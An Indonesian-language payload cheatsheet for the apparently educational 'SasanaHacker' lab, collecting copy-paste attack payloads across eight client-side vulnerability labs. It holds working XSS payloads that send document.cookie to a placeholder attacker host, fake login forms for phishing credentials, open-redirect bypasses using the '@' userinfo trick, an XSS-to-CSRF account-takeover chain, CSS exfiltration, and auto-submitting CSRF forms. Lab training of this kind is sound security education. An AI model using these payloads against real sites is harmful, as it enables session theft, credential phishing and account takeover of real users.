# Payload Cheatsheet — Semua Client-Side Vulnerability Cases

Kumpulan semua payload yang dipakai di 8 dokumen case (`HTML_INJECTION_CASES.MD`,
`OPEN_REDIRECT_CASES.MD`, `REFLECTED_XSS_CASES.MD`, `STORED_XSS_CASES.MD`,
`BLIND_XSS_CASES.md`, `DOM_XSS_CASES.MD`, `CSP_PLAYGROUND_CASES.md`,
`CSRF_CASES.MD`), disusun ulang jadi satu referensi cepat copy-paste. Ganti
`ALAMAT-PLAYGROUND` dengan alamat Attacker's Playground kalian
(`hostname:9000`), dan `*-HOST` dengan hostname lab yang sesuai.

---

## 1. HTML Injection (Teklom / Ulasin)

Titik suntik: `?q=` di Teklom (reflected), kolom ulasan di Ulasin (stored).
CSP ketat aktif (`script-src 'self'`) — semua payload event-handler mati,
cuma markup murni yang jalan.

**Case 1 — Buktiin sink:**
```html
<b>test</b>
```

**Case 2 — Defacement:**
```html
<h1 style="color:red">SITUS INI SUDAH DIRETAS</h1>
```
```html
<hr><marquee>Diretas oleh saya</marquee>
```

**Case 3 — Coba XSS klasik (semua gagal, buat validasi CSP):**
```html
<script>alert(1)</script>
```
```html
<img src=x onerror="alert(1)">
```
```html
<svg onload="alert(1)">
```
```html
<a href="javascript:alert(1)">klik</a>
```

**Case 4 — Fake UI / social engineering:**
```html
<b>[ADMIN]</b> Produk ini recall, hubungi cs@teklom-support-verify.example untuk refund
```
```html
✅ Terverifikasi
```
```html
⚠️ Stok terakhir!
```

**Case 5 — Iframe injection:**
```html
<iframe src="https://example.com" width="400" height="300"></iframe>
```
```html
<iframe src="..." style="border:none; position:relative;"></iframe>
```

**Case 6 — Fake login form phishing (BERBAHAYA):**
```html
<p><b>Sesi Anda berakhir, silakan login ulang:</b></p>
<form action="http://ALAMAT-PLAYGROUND/">
  <input name="username" placeholder="Username">
  <input name="password" type="password" placeholder="Password">
  <button type="submit">Login</button>
</form>
```

**Case 7 — Full-page redirect / hijack:**
```html
<meta http-equiv="refresh" content="0;url=https://situs-attacker.example">
```

**Case 8 — Chained (Teklom, disebar via URL):**
```
https://TEKLOM-HOST/labs/html-injection/teklom/search?q=<form action="http://ALAMAT-PLAYGROUND/">...</form>
```

---

## 2. Open Redirect (Twider / Klikin)

Titik suntik: `?next=` di Twider (murni client-side, tanpa validasi),
`?url=` di Klikin (ada validasi backend, tapi bisa dilewati).

**Case 1 — Buktiin gak divalidasi (Twider):**
```
/labs/open-redirect/twider/login?next=https://example.com
```

**Case 3 — Klikin, link biasa (munculin warning):**
```
https://situs-attacker.example
```
(di-post di kolom compose Klikin, otomatis jadi link ke
`/safe-redirect?url=https://situs-attacker.example`)

**Case 4 — Bypass validasi Klikin, trik `@` userinfo (BERBAHAYA):**
```
https://127.0.0.1:5173@situs-attacker.example/phishing
```
```
/labs/open-redirect/klikin/safe-redirect?url=https://127.0.0.1:5173@situs-attacker.example/phishing
```

**Case 5 — Phishing kredensial (Twider):**
```
https://TWIDER-HOST/labs/open-redirect/twider/login?next=http://ALAMAT-HALAMAN-PHISHING-KITA/
```

**Case 6 — Kombinasi "sesi berakhir":**
```
https://TWIDER-HOST/labs/open-redirect/twider/login?next=https://twiter-login-verify.example/relogin
```

---

## 3. Reflected XSS (Binzet)

Titik suntik: `?q=` (GET, method di URL), **tanpa CSP** — payload event-handler
beneran jalan.

**Case 1 — Buktiin sink:**
```
?q=<b>test</b>
```

**Case 2 — Coba `<script>` (tetap gagal, aturan browser bukan CSP):**
```html
<script>alert(1)</script>
```

**Case 3 — Event-handler jalan:**
```html
<img src=x onerror=alert(1)>
```
```html
<input autofocus onfocus=alert(1)>
```
```html
<svg onload=alert(1)>
```
```html
<details open ontoggle=alert(1)>
```

**Case 4 — Curi cookie:**
```html
<img src=x onerror="fetch('http://ALAMAT-PLAYGROUND-KITA/?msg='+document.cookie)">
```
Variasi tanpa `fetch` (image beacon):
```html
<img src=x onerror="this.src='http://ALAMAT-PLAYGROUND-KITA/?c='+document.cookie">
```

**Case 6 — Cara ngirim ke korban (link disamarkan):**
```
https://BINZET-HOST/labs/reflected-xss/binzet/search?q=<img src=x onerror="fetch('http://ALAMAT-PLAYGROUND/?msg='+document.cookie)">
```

**Case 7 — Payload senyap (tanpa `alert`):**
```html
<img src=x onerror="fetch('http://ALAMAT-PLAYGROUND/?msg='+document.cookie).then(()=>{})">
```

---

## 4. Stored XSS (Pirentest / Sematin)

Titik suntik: kolom komentar pin, **tanpa CSP**, tersimpan — kena semua
pengunjung. Pirentest: cookie `httponly=False`. Sematin: cookie
`httponly=True`+`secure=True`, tapi ada endpoint `PUT /profile` tanpa CSRF
token.

**Case 1 — Buktiin sink:**
```html
<b>test</b>
```
```html
<i>halo</i>
```

**Case 2 — Coba `<script>` (recap, tetap gagal):**
```html
<script>alert(1)</script>
```

**Case 3 — Event-handler jalan ke semua pengunjung:**
```html
<img src=x onerror=alert(1)>
```

**Case 4 — Curi cookie (Pirentest, `httponly=False`):**
```html
<img src=x onerror="fetch('http://ALAMAT-PLAYGROUND/?msg='+document.cookie)">
```

**Case 5 — Coba curi cookie di Sematin (GAGAL, `httponly=True`):**
```html
<img src=x onerror="fetch('http://ALAMAT-PLAYGROUND/?msg='+document.cookie)">
```

**Case 6 — Chaining ke `PUT /profile` Sematin (BERBAHAYA, account takeover tanpa curi cookie):**
```html
<img src=x onerror="fetch('/api/labs/stored-xss/sematin/profile', {
  method: 'PUT',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({full_name: 'Sudah Diretas', bio: 'Akun ini sudah dikuasai attacker'})
})">
```

---

## 5. Blind XSS (Tiketin)

Titik suntik: komentar tiket customer → dirender mentah di sisi **admin**
(`dangerouslySetInnerHTML`), sisi customer aman (escaped). Cookie
`httponly=False`. Wajib pakai kanal luar (Attacker's Playground) buat
verifikasi karena gak ada visibility langsung ke sisi admin.

**Case 2 — Post payload, gak kelihatan hasilnya dari sisi customer:**
```html
<img src=x onerror=alert('halo dari customer')>
```

**Case 3 — Buktikan lewat Attacker's Playground:**
```html
<img src=x onerror="fetch('http://ALAMAT-PLAYGROUND/?msg=blind-xss-tiketin')">
```

**Case 4 — Curi cookie admin:**
```html
<img src=x onerror="fetch('http://ALAMAT-PLAYGROUND/?msg='+document.cookie)">
```

**Case 7 — Payload senyap + label unik (kebiasaan profesional):**
```html
<img src=x onerror="fetch('http://ALAMAT-PLAYGROUND/?msg=tiketin-ticket-3-'+Date.now())">
```

---

## 6. DOM XSS (Travekola)

Titik suntik: `#name=` di fragment URL (`window.location.hash`), dibaca
lewat `useUrlHash()`, **tidak pernah dikirim ke server**, **tanpa CSP**.

**Case 1 — Buktiin sink:**
```
/labs/dom-xss/travekola/trip/bromo#name=<b>test</b>
```

**Case 2 — Tanpa reload (ganti hash langsung di address bar):**
```
#name=<b>coba</b>
```

**Case 3 — Coba `<script>` (recap, tetap gagal):**
```
#name=<script>alert(1)</script>
```

**Case 4 — Event-handler jalan:**
```
#name=<img src=x onerror=alert(1)>
```
```
#name=<svg onload=alert(1)>
```

**Case 6 — Curi cookie sesi LAB LAIN (BERBAHAYA, spesifik arsitektur SasanaHacker):**
```
#name=<img src=x onerror="fetch('http://ALAMAT-PLAYGROUND/?msg='+document.cookie)">
```

**Case 7 — Cara ngirim ke korban (link berisi fragment):**
```
https://TRAVEKOLA-HOST/labs/dom-xss/travekola/trip/bromo#name=<img src=x onerror="fetch('http://ALAMAT-PLAYGROUND/?msg='+document.cookie)">
```

---

## 7. CSP Playground (MyRebuplik)

Titik suntik: `?q=` di `Search.tsx`, murni client-side, tanpa backend. CSP
diatur manual lewat widget — payload sama, hasil beda tergantung preset.

**Preset CSP (widget "CSP Settings"):**
```
No CSP → (kosong)
```
```
Vulnerable (common misconfig):
default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'; object-src 'none'; base-uri 'self'
```
```
Strict (recommended):
default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'; object-src 'none'; base-uri 'self'
```

**Case 1 — Baseline "No CSP":**
```
?q=<script>alert(1)</script>   → tetap gagal (aturan browser)
?q=<img src=x onerror=alert(1)>   → berhasil
?q=<iframe src="https://example.com"></iframe>   → berhasil
```

**Case 2 — Preset "Vulnerable" (`unsafe-inline`):**
```
?q=<img src=x onerror=alert(1)>   → berhasil
?q=<style>body{background:red}</style>   → berhasil
?q=<script src="https://attacker.example/payload.js"></script>   → gagal
```

**Case 3 — Preset "Strict":**
```
?q=<img src=x onerror=alert(1)>   → gagal
?q=<svg onload=alert(1)>   → gagal
?q=<iframe src="https://example.com"></iframe>   → gagal (cross-origin), same-origin masih termuat
?q=<base href="https://attacker.example/">   → gagal (base-uri 'self')
?q=<style>body{background:red}</style>   → BERHASIL (style-src masih unsafe-inline)
```

**Case 4 — CSS attribute selector exfiltration (konsep, celah residual "Strict"):**
```html
<style>
  input[name="password"][value^="a"] { background: url(http://ALAMAT-PLAYGROUND/?leak=a); }
</style>
```

**Case 5 — Toggle manual, wildcard `script-src`:**
```
?q=<script src="https://attacker.example/payload.js"></script>   → tetap gagal (innerHTML rule)
```

**Case 6 — Freeform editor, nonce (custom policy):**
```
default-src 'self'; script-src 'self' 'nonce-abc123'; object-src 'none'; base-uri 'self'
```
```
?q=<script nonce="abc123">alert(1)</script>   → tetap gagal (innerHTML rule menang di atas nonce)
```

---

## 8. CSRF (Xosial / Jodohin)

Titik suntik: `POST /profile` (Xosial, `SameSite=None`), `GET
/profile/visibility` (Jodohin, bug method GET buat state-change).

**Case 2 — Xosial, auto-submit form CSRF (BERBAHAYA):**
```html
<html>
  <body>
    <form action="http://XOSIAL-HOST/api/labs/csrf/xosial/profile" method="POST">
      <input type="hidden" name="email" value="attacker@evil.example">
      <input type="hidden" name="bio" value="Akun ini sudah diambil alih">
    </form>
    <script>document.forms[0].submit()</script>
  </body>
</html>
```

**Case 3 — Coba di Xosial-safe (GAGAL, `SameSite=Lax`):**
sama persis payload Case 2, target `xosial-safe/profile`.

**Case 4 — Jodohin, pendekatan naif `<img>` (GAGAL):**
```html
<img src="http://JODOHIN-HOST/api/labs/csrf/jodohin/profile/visibility?visibility=public" style="display:none">
```

**Case 5 — Jodohin, link yang beneran diklik (BERHASIL):**
```html
<a href="http://JODOHIN-HOST/api/labs/csrf/jodohin/profile/visibility?visibility=public">
  Lihat siapa yang suka profil kamu!
</a>
```

**Case 6 — Verifikasi side-channel:**
```
GET /api/labs/csrf/jodohin/profiles/victim
```
(404 sebelum serangan → sukses sesudah serangan)

---

## Ringkasan pola payload lintas-lab

| Payload | Tujuan | Muncul di lab |
|---|---|---|
| `<b>test</b>` / `<i>halo</i>` | Buktiin sink render HTML | Semua lab HTML/XSS injection |
| `<script>alert(1)</script>` | Validasi aturan `parser-inserted` (selalu gagal di sink `innerHTML`) | Semua lab XSS |
| `<img src=x onerror=alert(1)>` | Payload event-handler dasar | Reflected/Stored/Blind/DOM XSS, CSP Playground |
| `<img src=x onerror="fetch('http://ALAMAT-PLAYGROUND/?msg='+document.cookie)">` | Curi `document.cookie` | Reflected/Stored/Blind/DOM XSS |
| `<form action="http://ALAMAT-PLAYGROUND/">...</form>` | Phishing kredensial | HTML Injection, CSRF |
| `<iframe src="...">` | Ambil real-estate halaman / clickjacking | HTML Injection, CSP Playground |
| `<meta http-equiv="refresh" content="0;url=...">` | Bajak seluruh halaman | HTML Injection |
| `https://TRUSTED-HOST@attacker.example/...` | Bypass validasi URL berbasis substring | Open Redirect |
| `#name=<payload>` | Sink client-side murni, gak pernah ke server | DOM XSS |
| `fetch(url, {credentials:'include', ...})` disisipkan di XSS | Chaining XSS → CSRF (aksi tanpa baca cookie) | Stored XSS (Sematin) |

Semua payload di atas cuma untuk lingkungan lab SasanaHacker. Jangan pernah
coba pola yang sama ke situs orang lain tanpa izin resmi.
